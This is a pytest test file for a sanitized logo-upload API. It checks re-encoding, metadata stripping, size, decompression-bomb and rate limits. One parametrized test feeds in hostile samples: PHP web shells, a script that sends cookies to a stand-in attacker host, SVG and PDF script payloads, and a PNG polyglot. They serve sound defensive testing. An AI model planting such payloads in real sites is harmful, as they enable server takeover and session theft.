"""Logo upload - the safe replacement for server-side fetching of ``logo_url``."""

from __future__ import annotations

import io

import pytest
from PIL import Image, PngImagePlugin

from app import repositories as repo
from app.services.images import InvalidImageError, sanitize_logo
from tests.conftest import World


def png_bytes(size=(64, 32), *, metadata: str | None = None, mode: str = "RGBA") -> bytes:
    image = Image.new(mode, size, (35, 64, 143, 255) if mode == "RGBA" else 0)
    info = None
    if metadata:
        info = PngImagePlugin.PngInfo()
        info.add_text("Comment", metadata)
    buffer = io.BytesIO()
    image.save(buffer, format="PNG", pnginfo=info)
    return buffer.getvalue()


def jpeg_bytes() -> bytes:
    buffer = io.BytesIO()
    Image.new("RGB", (40, 20), (200, 30, 30)).save(buffer, format="JPEG", quality=85)
    return buffer.getvalue()


def upload(world: World, content: bytes, filename: str = "logo.png", content_type: str = "image/png"):
    return world.client.put(
        f"/api/v1/companies/{world.alfa_id}/logo",
        files={"file": (filename, io.BytesIO(content), content_type)},
        headers=world.auth("anna"),
    )


def stored_logo(world: World) -> bytes | None:
    with world.db() as conn:
        return repo.get_company_logo(conn, world.alfa_id)


def test_valid_png_is_accepted_and_reencoded_without_metadata(world: World) -> None:
    response = upload(world, png_bytes(metadata="GPS 52.2297,21.0122 / internal-secret"))
    assert response.status_code == 204
    logo = stored_logo(world)
    assert logo is not None
    assert logo.startswith(b"\x89PNG\r\n\x1a\n")
    assert b"internal-secret" not in logo
    company = world.client.get(f"/api/v1/companies/{world.alfa_id}", headers=world.auth("anna")).json()
    assert company["has_logo"] is True


def test_logo_appears_in_new_invoices(world: World) -> None:
    assert upload(world, png_bytes()).status_code == 204
    invoice = world.create_invoice("anna", world.alfa_id)
    pdf = world.client.get(invoice["pdf_url"], headers=world.auth("anna")).content
    assert b"/Subtype /Image" in pdf


def test_jpeg_is_accepted(world: World) -> None:
    assert upload(world, jpeg_bytes(), "logo.jpg", "image/jpeg").status_code == 204
    assert stored_logo(world).startswith(b"\x89PNG")


@pytest.mark.parametrize(
    ("content", "filename", "content_type"),
    [
        (b"<?php system($_GET['cmd']); ?>", "logo.png", "image/png"),  # web shell disguised as PNG
        (b"<script>fetch('//evil.example/'+document.cookie)</script>", "logo.png", "image/png"),
        (b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', "logo.svg", "image/svg+xml"),
        (b"GIF89a\x01\x00\x01\x00\x00\x00\x00;", "logo.gif", "image/gif"),
        (b"%PDF-1.7\n1 0 obj<</OpenAction<</JS(app.alert(1))>>>>", "logo.pdf", "application/pdf"),
        (b"MZ\x90\x00" + b"\x00" * 64, "logo.exe", "application/octet-stream"),
        (b"\x89PNG\r\n\x1a\n" + b"\x00" * 40, "logo.png", "image/png"),  # magic bytes only, broken body
    ],
)
def test_malicious_or_invalid_files_are_rejected(world: World, content, filename, content_type) -> None:
    response = upload(world, content, filename, content_type)
    assert response.status_code == 415
    assert stored_logo(world) is None


def test_polyglot_payload_is_stripped_by_reencoding(world: World) -> None:
    polyglot = png_bytes() + b"<?php echo shell_exec($_GET['c']); ?>"
    assert upload(world, polyglot).status_code == 204
    logo = stored_logo(world)
    assert b"<?php" not in logo
    assert b"shell_exec" not in logo


def test_oversized_upload_is_rejected(world: World) -> None:
    big = png_bytes() + b"\x00" * (world.settings.max_logo_bytes + 1)
    assert upload(world, big).status_code == 413


def test_decompression_bomb_is_rejected() -> None:
    bomb = png_bytes(size=(5000, 5000), mode="1")  # tiny file, 25 Mpx when decoded
    assert len(bomb) < 50_000
    with pytest.raises(InvalidImageError, match="dimensions"):
        sanitize_logo(bomb, max_bytes=512 * 1024)


def test_empty_file_is_rejected() -> None:
    with pytest.raises(InvalidImageError):
        sanitize_logo(b"", max_bytes=1024)


def test_large_logo_is_downscaled() -> None:
    result = sanitize_logo(png_bytes(size=(1900, 800)), max_bytes=512 * 1024)
    with Image.open(io.BytesIO(result)) as image:
        assert image.width <= 1200
        assert image.height <= 400


def test_logo_can_be_removed(world: World) -> None:
    assert upload(world, png_bytes()).status_code == 204
    response = world.client.delete(f"/api/v1/companies/{world.alfa_id}/logo", headers=world.auth("anna"))
    assert response.status_code == 204
    assert stored_logo(world) is None


def test_upload_is_rate_limited(make_world) -> None:
    world = make_world(logo_uploads_per_minute=2)
    assert upload(world, png_bytes()).status_code == 204
    assert upload(world, png_bytes()).status_code == 204
    assert upload(world, png_bytes()).status_code == 429
